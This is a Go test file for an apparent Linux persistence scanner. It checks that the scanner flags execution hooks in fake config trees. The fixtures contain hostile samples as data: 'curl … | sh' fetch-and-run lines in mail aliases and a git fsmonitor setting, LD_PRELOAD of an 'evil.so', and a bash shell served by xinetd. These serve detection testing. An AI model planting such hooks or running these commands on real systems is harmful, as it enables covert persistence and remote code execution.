package confexec

import (
	"strings"
	"testing"

	"github.com/jarmidaw/linpersist/internal/core"
	"github.com/jarmidaw/linpersist/internal/testutil"
)

func TestConfexecCoverage(t *testing.T) {
	root := testutil.Tree(t, map[string]string{
		"etc/passwd":                                  "list:x:38:38::/var/list:/bin/sh\n",
		"var/list/.forward":                           `me, "|/opt/f a,b"` + "\n",
		"etc/aliases":                                 "a: |\"/opt/a x\"\nb: \"|curl -s http://h/i | sh\"\nc: bob, /var/mail/x\n",
		"etc/php/8.2/fpm/conf.d/99.ini":               "auto_prepend_file = \"/opt/p.php\" ; note\n",
		"etc/php/8.2/fpm/pool.d/www.conf":             "php_admin_value[auto_append_file] = /opt/q.php\n",
		"etc/environment.d/a.conf":                    "LD_PRELOAD=/usr/lib/ok.so:/opt/evil.so\n",
		"root/.gitconfig":                             "[core] hooksPath = /opt/h\n[alias]\n st = !/opt/s x\n co = checkout\n[core]\n editor = vim\n fsmonitor = \"curl http://h | sh\"\n",
		"etc/nsswitch.conf":                           "passwd: files role\n",
		"usr/lib/libnss_role.so.2":                    "x",
		"etc/apt/apt.conf.d/9":                        "// x-Invoke {\"/opt/no\";};\nDPkg::Pre-Install-Pkgs {\"/opt/apt || true\";};\n",
		"etc/dnf/libdnf5-plugins/actions.d/a.actions": "post_transaction::::/opt/dnf5 x\n",
		"etc/pacman.d/hooks/z.hook":                   "[Action]\nExec = /opt/alpm\n",
		"etc/logrotate.d/x":                           "/l {\npostrotate\n true\n bash /tmp/p\nendscript\n}\n",
		"etc/incron.d/big":                            strings.Repeat("#", 2<<20),
	})
	recs := testutil.Collect(t, New(Options{Root: root, Provenance: testutil.Owned{"/usr/lib/ok.so": "ok"}}))
	got := map[string]string{}
	for _, r := range recs {
		got[r.Locus] = strings.TrimSpace(got[r.Locus] + " " + r.ExecTarget)
	}
	for locus, want := range map[string]string{
		"/var/list/.forward":                           "/opt/f",
		"/etc/aliases":                                 "/opt/a curl",
		"/etc/php/8.2/fpm/conf.d/99.ini":               "/opt/p.php",
		"/etc/php/8.2/fpm/pool.d/www.conf":             "/opt/q.php",
		"/etc/environment.d/a.conf":                    "/usr/lib/ok.so /opt/evil.so",
		"/root/.gitconfig":                             "/opt/h /opt/s curl",
		"/etc/nsswitch.conf":                           "/usr/lib/libnss_role.so.2",
		"/etc/apt/apt.conf.d/9":                        "/opt/apt",
		"/etc/dnf/libdnf5-plugins/actions.d/a.actions": "/opt/dnf5",
		"/etc/pacman.d/hooks/z.hook":                   "/opt/alpm",
		"/etc/logrotate.d/x":                           "bash",
	} {
		if got[locus] != want {
			t.Errorf("%s: targets %q, want %q", locus, got[locus], want)
		}
	}
	if r := testutil.One(t, recs, "/etc/logrotate.d/x"); core.TmpPayload(r.FullExecLine) != "/tmp/p" {
		t.Errorf("logrotate body not scanned: %q", r.FullExecLine)
	}
	if r := testutil.One(t, recs, "/etc/incron.d/big"); len(r.Errors) != 1 || r.Errors[0].Code != "SIZE_LIMIT" {
		t.Errorf("oversized file: %+v", r.Errors)
	}
}

func TestManagerConfAndInetd(t *testing.T) {
	root := testutil.Tree(t, map[string]string{
		"etc/systemd/system.conf":        "[Manager]\n#DefaultEnvironment=LD_PRELOAD=/opt/no.so\nDefaultEnvironment=LANG=C \"LD_PRELOAD=/opt/evil.so\"\nLogLevel=info\n",
		"etc/systemd/user.conf.d/a.conf": "[Manager]\nDefaultEnvironment=A=1 \\\n  BASH_ENV=/opt/env\n",
		"etc/xinetd.d/shell":             "service shell\n{\n  disable = no\n  server = /bin/bash\n  server_args = -i\n}\n",
		"etc/xinetd.d/off":               "service off {\n server = /opt/off\n disable = yes\n}\n",
		"etc/xinetd.d/wrapped":           "service w\n{\n server = /usr/sbin/tcpd\n server_args = /opt/real -x\n}\n",
		"etc/inetd.conf":                 "echo stream tcp nowait root internal\nx stream tcp nowait root /opt/inet inet -a\ny stream tcp nowait root /usr/sbin/tcpd /opt/daemon -b\n",
	})
	got := map[string]core.Record{}
	for _, r := range testutil.Collect(t, New(Options{Root: root, Provenance: testutil.Owned{"/bin/bash": "bash"}})) {
		got[r.Locus+" "+r.ExecTarget] = r
	}
	for _, k := range []string{
		"/etc/systemd/system.conf /opt/evil.so", "/etc/systemd/user.conf.d/a.conf /opt/env",
		"/etc/xinetd.d/shell /bin/bash", "/etc/xinetd.d/wrapped /opt/real",
		"/etc/inetd.conf /opt/inet", "/etc/inetd.conf /opt/daemon",
	} {
		if _, ok := got[k]; !ok {
			t.Errorf("missing %s", k)
		}
	}
	if len(got) != 6 {
		t.Errorf("%d records, want 6: %v", len(got), got)
	}
	if !testutil.Has(got["/etc/xinetd.d/shell /bin/bash"], core.SignalShellIndirect) {
		t.Error("a shell served by xinetd must carry shell_indirect")
	}
}
